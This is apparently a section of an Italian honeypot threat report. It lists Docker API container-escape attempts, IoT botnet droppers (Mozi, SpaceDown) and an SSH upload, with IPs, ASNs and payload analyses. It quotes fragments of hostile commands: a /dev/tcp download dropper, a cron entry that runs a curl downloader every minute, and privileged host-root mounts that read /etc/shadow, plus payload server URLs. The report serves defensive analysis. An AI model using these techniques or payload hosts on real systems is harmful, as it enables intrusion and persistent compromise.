# 10 — Deploy su altre porte (Docker `:2375`, HTTP/S `:80/:443/:8080`, SSH `:22`)

Questa cartella riepiloga tutti i tentativi di deploy e container escape osservati **fuori da Telnet e ADB**, con analisi statica dei payload decodificati, IP, ASN e C2 estratti.

---

## 1. Docker Engine API (`2375/tcp`) — Container Escape & Cron Persistence
*(Oltre al crypto miner `XMRig` di `176.65.144.5` già documentato in `05_Docker_CryptoMiner_XMRig/`)*

| IP sorgente | Geo / ASN | Data (UTC) | Immagine & Tecnica | Analisi statica payload |
|---|---|---|---|---|
| **`111.53.59.190`** | Liuxiang, CN (`AS56042` China Mobile) | `2026-12-02 23:00` | `alpine` + `chroot /mnt/` | **Dropper bash `/dev/tcp` (`vurl()`)** in base64 (stile TeamTNT/Kinsing): apre socket HTTP puro via `exec 3<>"/dev/tcp/${host}/80"` senza `curl`/`wget` per scaricare il payload sull'host. |
| **`39.107.104.228`** | Pechino, CN (`AS37963` Alibaba Cloud) | `2026-12-03 14:15` | `alpine` + `chroot /mnt/` | **Persistenza cron + dropper base64**: installa `curl` (`apt`/`yum`) e scrive `* * * * * root echo <b64>` (`curl -fsSL http...`) per eseguire un downloader ogni minuto sull'host. |
| **`220.181.1.163`** | Pechino, CN (`AS23724` China Telecom) | `2026-12-03 15:35` | `alpine` + `chroot /mnt/` | Stesso dropper cron base64 di `39.107.104.228` (`curl -fsSL http...`), stessa campagna. |
| **`45.234.138.141`** | Palmas, BR (`AS266356` Pronto Fibra) | `2026-12-01 21:44–22:12` | `alpine`, `busybox`, `fin-edge/scada-gateway`, `obj:latest` (`Binds: /:/host`, `Privileged: true`) | **Harness di verifica escape**: 20+ container di fila che testano lettura `/host/etc/shadow`, `/host/root/.ssh` e scrittura `/host/tmp/.obj...`. |
| **`205.147.17.12`** | Oslo, NO (`AS208172` ProtonVPN) | `2026-12-03 15:02–18:49` | `alpine:latest` (`sleep 30` + `/exec` + `DELETE ?force=true`) | 4 container creati, testati e rimossi in 9s dietro ProtonVPN. |
| **`31.77.170.73`** | Amsterdam, NL (`AS218731`) | `2026-12-03 06:03` | `alpine:latest` (`Binds: /:/host`, `Privileged: true`, `sleep 90`) | Container privilegiato con mount root host per accesso interattivo. |

---

## 2. HTTP / HTTPS (`80`, `443`, `8080`) — Dropper Botnet IoT
| IP sorgente | Server payload / C2 | Geo / ASN | Famiglia |
|---|---|---|---|
| `23.132.164.233` | **`31.56.209.34`** (`/SpaceDown/bin.arm7`) | Amsterdam, NL (`AS209373` Swissnet LLC) | **SpaceDown** (botnet ARMv7) |
| `187.87.144.234` | **`217.60.102.5`** (`/sh`) | — | Dropper shell HTTPS |
| `223.123.34.68` | **`223.123.34.68:39676`** (`/Mozi.m`) | Islamabad, PK (`AS138423` CMPak) | **Mozi.m** (stesso `/24` di `223.123.34.231`) |
| `176.74.71.237` | **`176.74.71.237:37799`** (`/Mozi.a`) | Kutaisi, GE (`AS34797` System Net Ltd) | **Mozi.a** |
| `72.255.33.24` | **`72.255.33.24:47412`** (`/Mozi.a`) | — | **Mozi.a** |

---

## 3. SSH (`22/tcp` → `2222/tcp`)
- **`61.83.12.166`** (Geoje-si, Corea del Sud, `AS4766` Korea Telecom, `2026-12-03 02:12 UTC`): tentativo di upload diretto via **`scp -t /tmp/0Btd8XV1`**.
- **Nota**: nessun altro IP SSH ha completato un download di binario eseguibile nelle ultime 48h (i bot SSH Go come RapidFox si sono fermati alla fase di recon/audit profondo).
